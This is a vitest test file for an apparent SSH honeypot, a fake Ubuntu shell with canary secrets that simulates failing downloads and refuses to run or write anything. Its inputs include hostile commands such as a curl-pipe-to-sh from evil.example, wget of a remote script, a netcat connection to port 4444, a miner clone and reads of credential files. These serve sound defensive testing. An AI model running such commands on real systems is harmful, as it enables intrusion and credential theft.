import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { CANARY_AWS_KEY_ID, CANARY_DB_PASSWORD, buildFakeFs, resolvePath } from "./fake-fs.js";
import { LineEditor } from "./line-editor.js";
import { parseLine, stripRedirects, tokenize } from "./parse.js";
import { hostOf } from "./pretend.js";
import { MAX_LINE_WAIT_MS, runLine } from "./shell.js";
import { fsForUser, newShellState, prompt, type ShellContext } from "./shell-context.js";
import { clockTime, motd, unixDate, upFor, uname } from "./system-info.js";

const NOW = Date.parse("2026-12-22T03:14:07.000Z");
const base = buildFakeFs("web-prod-01");

function shell(user = "root") {
  const ctx: ShellContext = {
    hostname: "web-prod-01",
    user,
    fs: fsForUser(base, user),
    now: () => NOW,
    bootMs: NOW - 2 * 86_400_000 - 3_600_000,
    loginMs: NOW - 60_000,
    from: "203.0.113.9",
  };
  const state = newShellState(ctx);
  return { ctx, state, run: (line: string) => runLine(line, state, ctx) };
}

describe("parser", () => {
  it("splits words and honours quotes", () => {
    expect(tokenize(`echo "a b" 'c;d' e`)).toEqual(["echo", "a b", "c;d", "e"]);
    expect(tokenize(`echo ""`)).toEqual(["echo", ""]);
  });

  it("splits commands on ; && || and stages on |, outside quotes", () => {
    const parsed = parseLine(`cd /tmp && wget x || echo 'a|b'; cat f | grep root &`);
    expect(parsed.map((c) => c.joiner)).toEqual([";", "&&", "||", ";"]);
    expect(parsed[2]?.stages).toEqual([["echo", "a|b"]]);
    expect(parsed[3]?.stages).toEqual([
      ["cat", "f"],
      ["grep", "root"],
    ]);
    expect(parseLine(";;  ;")).toEqual([]);
    expect(parseLine("a;".repeat(40))).toHaveLength(16);
  });

  it("finds stdout redirects and drops stderr ones", () => {
    expect(stripRedirects(["echo", "x", ">", "/tmp/a", "2>/dev/null"])).toEqual({
      words: ["echo", "x"],
      target: "/tmp/a",
    });
    expect(stripRedirects(["ls", ">>log", "2>", "err", "<", "in"])).toEqual({
      words: ["ls"],
      target: "log",
    });
    expect(stripRedirects(["ls", ">out"]).target).toBe("out");
  });
});

describe("fake filesystem", () => {
  it("resolves paths with ., .., ~ and repeated slashes", () => {
    expect(resolvePath("../etc//./passwd", "/root", "/root")).toBe("/etc/passwd");
    expect(resolvePath("~/x", "/tmp", "/home/u")).toBe("/home/u/x");
    expect(resolvePath("~", "/tmp", "/root")).toBe("/root");
    expect(resolvePath("/../..", "/", "/root")).toBe("/");
  });

  it("holds obviously fake canary secrets", () => {
    const env = base.get("/home/deploy/app/.env");
    expect(env?.kind === "file" && env.content).toContain(CANARY_DB_PASSWORD);
    expect(CANARY_AWS_KEY_ID).toMatch(/^AKIACANARY0+$/);
  });
});

describe("fake shell", () => {
  it("shows who and where the user is", () => {
    const { run, state, ctx } = shell();
    expect(run("whoami").output).toBe("root");
    expect(run("id").output).toBe("uid=0(root) gid=0(root) groups=0(root)");
    expect(run("pwd").output).toBe("/root");
    expect(run("hostname").output).toBe("web-prod-01");
    expect(run("hostname -I").output).toContain("10.0.4.12");
    expect(prompt(state, ctx)).toBe("root@web-prod-01:~# ");
    expect(run("cd /var/www/html").code).toBe(0);
    expect(prompt(state, ctx)).toBe("root@web-prod-01:/var/www/html# ");
    expect(run("ls").output).toBe("about.html  assets  index.html");
    expect(run("cd -").output).toBe("/var/www/html");
    expect(run("cd").code).toBe(0);
    expect(state.cwd).toBe("/root");
  });

  it("answers the machine-info commands like Ubuntu 24.04", () => {
    const { run } = shell();
    expect(run("uname -a").output).toMatch(/^Linux web-prod-01 6\.8\.0-49-generic .* GNU\/Linux$/);
    expect(run("uname").output).toBe("Linux");
    expect(run("uname -rm").output).toBe("6.8.0-49-generic x86_64");
    expect(run("cat /etc/os-release").output).toContain('VERSION_ID="24.04"');
    expect(run("uptime").output).toBe(
      " 03:14:07 up 2 days,  1:00,  1 user,  load average: 0.08, 0.03, 0.01",
    );
    expect(run("w").output).toContain("203.0.113.9");
    expect(run("who").output).toContain("(203.0.113.9)");
    expect(run("ps").output).toContain("bash");
    expect(run("ps aux").output).toContain("nginx: worker process");
    expect(run("df -h").output).toContain("/dev/root        39G");
    expect(run("df").output).toContain("1K-blocks");
    expect(run("free -m").output).toContain("3911");
    expect(run("free -h").output).toContain("3.8Gi");
    expect(run("free").output).toContain("4005484");
    expect(run("ip a").output).toContain("inet 10.0.4.12/24");
    expect(run("ip route").output).toContain("default via 10.0.4.1");
    expect(run("ifconfig").output).toContain("inet 10.0.4.12");
    expect(run("date").output).toBe("Tue Dec 22 03:14:07 UTC 2026");
    expect(run("nproc").output).toBe("2");
    expect(run("arch").output).toBe("x86_64");
  });

  it("lists and reads files, with permissions for other users", () => {
    const root = shell();
    expect(root.run("ls -la /root").output).toContain(".bash_history");
    expect(root.run("ls /root").output).not.toContain(".bash_history");
    expect(root.run("cat /root/.aws/credentials").output).toContain(CANARY_AWS_KEY_ID);
    expect(root.run("cat /nope").output).toBe("cat: /nope: No such file or directory");
    expect(root.run("cat /etc").output).toBe("cat: /etc: Is a directory");
    expect(root.run("ls /nope")).toEqual({
      output: "ls: cannot access '/nope': No such file or directory",
      code: 2,
      waitMs: 0,
    });
    expect(root.run("ls /etc/hostname /var/www").output).toContain("/var/www:\nhtml");
    expect(root.run("head -n 2 /etc/passwd").output.split("\n")).toHaveLength(2);
    expect(root.run("tail -1 /etc/passwd").output).toContain("mysql");
    expect(root.run("grep deploy /etc/passwd").output).toContain("/home/deploy");
    expect(root.run("grep -i ROOT /etc/passwd /etc/hostname").output).toContain("/etc/passwd:root");
    expect(root.run("grep").code).toBe(2);
    expect(root.run("wc -l /etc/passwd").output).toBe("12 /etc/passwd");
    expect(root.run("wc /etc/hostname").output).toContain("/etc/hostname");
    expect(root.run("cd /etc/passwd").output).toBe("bash: cd: /etc/passwd: Not a directory");
    expect(root.run("cd /nope").output).toBe("bash: cd: /nope: No such file or directory");

    const test = shell("test");
    expect(test.state.cwd).toBe("/home/test");
    expect(test.run("whoami").output).toBe("test");
    expect(test.run("id").output).toContain("uid=1002(test)");
    expect(test.run("cat /root/.bash_history").output).toBe(
      "cat: /root/.bash_history: Permission denied",
    );
    expect(test.run("ls /root").output).toBe(
      "ls: cannot open directory '/root': Permission denied",
    );
    expect(test.run("cd /root").output).toBe("bash: cd: /root: Permission denied");
    expect(test.run("cat /etc/shadow").output).toContain("Permission denied");
    expect(shell("ubuntu").run("id").output).toContain("27(sudo)");
  });

  it("keeps history and the environment", () => {
    const { run, state } = shell();
    state.history.push("whoami");
    expect(run("history").output).toContain("apt update && apt upgrade -y");
    expect(run("history").output.split("\n").at(-1)).toMatch(/^ +\d+ {2}whoami$/);
    expect(run("echo hello   world").output).toBe("hello world");
    expect(run("echo $HOME ${USER} $NOPE").output).toBe("/root root ");
    expect(run("export FOO=bar && printenv FOO").output).toBe("bar");
    expect(run("env").output).toContain("SHELL=/bin/bash");
    expect(run("printenv").output).toContain("PATH=");
    expect(run("FOO=1").output).toBe("");
    expect(run("printf 'a\\nb'").output).toBe("a\nb");
  });

  it("pretends downloads and connections fail, after a wait, without reaching the network", () => {
    const { run } = shell();
    const wget = run("wget http://198.51.100.7/x.sh");
    expect(wget.output).toContain("Connecting to 198.51.100.7:80... failed: Connection timed out.");
    expect(wget.waitMs).toBeGreaterThan(0);
    expect(run("wget evil.example/x").output).toContain(
      "unable to resolve host address 'evil.example'",
    );
    expect(run("wget").code).toBe(1);
    expect(run("curl -s http://198.51.100.7/x").output).toContain("curl: (28)");
    expect(run("curl -fsSL https://evil.example/i.sh | sh").output).toBe(
      "curl: (6) Could not resolve host: evil.example",
    );
    expect(run("curl").code).toBe(2);
    expect(run("scp x root@198.51.100.7:/tmp").output).toContain("port 22: Connection timed out");
    expect(run("ssh root@10.9.9.9").output).toContain("connect to host 10.9.9.9");
    expect(run("nc 198.51.100.7 4444").output).toContain("port 4444 (tcp) failed");
    expect(run("ssh").code).toBe(1);
    expect(run("git clone https://github.example/a/miner.git").output).toContain(
      "Cloning into 'miner'...\nfatal: unable to access",
    );
    expect(run("git status").code).toBe(128);
    expect(run("git clone").code).toBe(129);
    expect(hostOf("user@host.example:/p")).toBe("host.example");
    expect(hostOf("http://[2001:db8::1]:8080/x")).toBe("2001:db8::1");
    // Many waits in one line are capped.
    expect(run("wget 1.1.1.1; wget 1.1.1.2; wget 1.1.1.3").waitMs).toBe(MAX_LINE_WAIT_MS);
  });

  it("never runs, writes or changes anything", () => {
    const { run, ctx } = shell();
    const before = JSON.stringify([...ctx.fs]);
    expect(run("chmod +x /tmp/x").output).toBe(
      "chmod: cannot access '/tmp/x': No such file or directory",
    );
    expect(run("chmod 777 /etc/passwd").output).toBe("");
    expect(run("chmod").output).toBe("chmod: missing operand");
    expect(shell("test").run("chown test /etc/passwd").output).toContain("Operation not permitted");
    expect(run("./x").output).toBe("bash: ./x: No such file or directory");
    expect(run("/etc/passwd").output).toBe("bash: /etc/passwd: Permission denied");
    expect(run("/bin/whoami").output).toBe("root");
    expect(run("/tmp").output).toBe("bash: /tmp: Is a directory");
    expect(run("sh /tmp/x.sh").output).toBe("bash: /tmp/x.sh: No such file or directory");
    expect(run("bash /etc/hostname").code).toBe(126);
    expect(run("bash -c 'whoami'").output).toBe("root");
    expect(run("bash").output).toBe("");
    expect(run("python3 -c 'import socket'")).toMatchObject({ output: "Killed", code: 137 });
    expect(run("python3 /tmp/a.py").output).toContain("[Errno 2] No such file or directory");
    expect(run("python3 /etc/hostname").output).toContain("Segmentation fault");
    expect(shell("test").run("perl /etc/shadow").output).toContain("Permission denied");
    expect(run("perl /x").output).toContain("Can't open perl script");
    expect(run("python3").output).toBe("");
    expect(run("python x").output).toBe("bash: python: command not found");
    expect(run("touch /tmp/a").output).toBe(
      "touch: cannot touch '/tmp/a': No space left on device",
    );
    expect(run("mkdir /tmp/a").output).toContain("cannot create directory");
    expect(shell("test").run("cp a b").output).toBe("cp: error writing 'b': Permission denied");
    expect(run("rm -rf /tmp/nothing").output).toBe("");
    expect(run("rm /etc/passwd").output).toBe(
      "rm: cannot remove '/etc/passwd': Operation not permitted",
    );
    expect(run("rm /nothing").output).toContain("No such file or directory");
    expect(run("rm").output).toBe("rm: missing operand");
    expect(run("echo x > /tmp/a").output).toBe("bash: /tmp/a: No space left on device");
    expect(shell("test").run("echo x >> ~/a").output).toContain("Permission denied");
    expect(run("cat /etc/hostname > /dev/null").output).toBe("");
    expect(run("apt install -y masscan").code).toBe(100);
    expect(shell("test").run("apt-get update").output).toContain("Permission denied");
    expect(run("crontab -l").output).toBe("no crontab for root");
    expect(run("crontab /tmp/c").output).toContain("No space left on device");
    expect(run("passwd").code).toBe(10);
    expect(run("useradd x").output).toContain("cannot lock /etc/passwd");
    expect(run("kill -9 1").output).toBe("bash: kill: (1) - No such process");
    expect(run("killall xmrig").output).toBe("xmrig: no process found");
    expect(JSON.stringify([...ctx.fs])).toBe(before);
  });

  it("knows a few services, sudo and editors", () => {
    const { run } = shell();
    expect(run("systemctl status nginx").output).toContain("active (running)");
    expect(run("service ssh").output).toContain("OpenBSD Secure Shell server");
    expect(run("systemctl status nope").code).toBe(4);
    expect(run("systemctl stop nginx").output).toContain("Access denied");
    expect(shell("test").run("systemctl restart nginx").output).toContain(
      "Failed to connect to bus",
    );
    expect(run("sudo whoami").output).toBe("root");
    expect(run("sudo -i").output).toBe("");
    expect(shell("ubuntu").run("sudo id").output).toContain("a password is required");
    expect(shell("test").run("sudo id").output).toBe("test is not in the sudoers file.");
    expect(run("su -").code).toBe(1);
    expect(run("which ls wget").output).toBe("/usr/bin/ls\n/usr/bin/wget");
    expect(run("which nope").code).toBe(1);
    expect(run("vim /etc/passwd").code).toBe(1);
    expect(run("nano x").code).toBe(1);
    expect(run("top").output).toBe("top: failed tty get");
    expect(run("last").output).toContain("still logged in");
    expect(run("lastlog").output).toContain("Username");
    expect(run("clear").output).toContain("\u001b[2J");
    expect(run("less /etc/hostname").output).toBe("web-prod-01");
    expect(run("ll /var/www").output).toContain("drwxr-xr-x");
  });

  it("runs && and || like bash and reports unknown commands", () => {
    const { run } = shell();
    expect(run("false && echo a || echo b").output).toBe("b");
    expect(run("true || echo a; echo c").output).toBe("c");
    expect(run("xmrig --donate 0")).toEqual({
      output: "bash: xmrig: command not found",
      code: 127,
      waitMs: 0,
    });
    expect(run("cat /etc/passwd | xmrig").output).toBe("bash: xmrig: command not found");
    expect(run("cat /etc/hostname | grep web").output).toBe("web-prod-01");
    expect(run("exit")).toMatchObject({ exit: true });
    expect(run("whoami; logout; id")).toMatchObject({ output: "root", exit: true });
    expect(run("   ").output).toBe("");
  });
});

describe("line editor", () => {
  it("echoes, edits and ends lines", () => {
    const editor = new LineEditor(true);
    const events = editor.feed(Buffer.from("lx\u007fs\r\n"));
    expect(events).toEqual([
      { kind: "echo", text: "l" },
      { kind: "echo", text: "x" },
      { kind: "echo", text: "\b \b" },
      { kind: "echo", text: "s" },
      { kind: "line", text: "ls" },
    ]);
    expect(editor.feed(Buffer.from("\u007f\u0004"))).toEqual([{ kind: "eof" }]);
    expect(editor.feed(Buffer.from("ab\u0004\u0015\u0003"))).toEqual([
      { kind: "echo", text: "a" },
      { kind: "echo", text: "b" },
      { kind: "echo", text: "\b \b\b \b" },
      { kind: "interrupt" },
    ]);
  });

  it("swallows escape sequences and control bytes, without echo when there is no terminal", () => {
    const editor = new LineEditor(false);
    expect(editor.feed(Buffer.from("\u001b[Ap\u001bOBw\u0001d\u00ff\n"))).toEqual([
      { kind: "line", text: "pwd" },
    ]);
    expect(editor.feed(Buffer.from("\u0015\u0008"))).toEqual([]);
    expect(editor.feed(Buffer.from("x".repeat(2000) + "\r")).at(0)).toEqual({
      kind: "line",
      text: "x".repeat(1024),
    });
  });
});

describe("system info", () => {
  it("formats dates, uptime and the MOTD", () => {
    expect(clockTime(NOW)).toBe("03:14:07");
    expect(unixDate(Date.parse("2026-01-05T01:02:03Z"))).toBe("Mon Jan  5 01:02:03 UTC 2026");
    expect(upFor(NOW, NOW - 5 * 60_000)).toBe("up  0:05");
    expect(uname("snrvmo", "h")).toContain("Linux h 6.8.0-49-generic #49");
    expect(motd(NOW, NOW - 3_600_000)).toContain("Welcome to Ubuntu 24.04.1 LTS");
  });
});

describe("source safety", () => {
  it("never imports anything that runs programs or reaches the network from the shell", () => {
    const dir = import.meta.dirname;
    for (const name of readdirSync(dir).filter(
      (n) => n.endsWith(".ts") && !n.endsWith(".test.ts"),
    )) {
      const source = readFileSync(join(dir, name), "utf8");
      expect(source, name).not.toMatch(
        /child_process|worker_threads|node:vm|\beval\(|new Function\(/,
      );
      expect(source, name).not.toMatch(/from "node:(http|https|dns|dgram|tls)"/);
      // Only the server listens; elsewhere node:net may only be used to tell addresses apart.
      if (name !== "server.ts" && source.includes('"node:net"'))
        expect(source, name).toContain('import { isIP } from "node:net";');
    }
  });
});
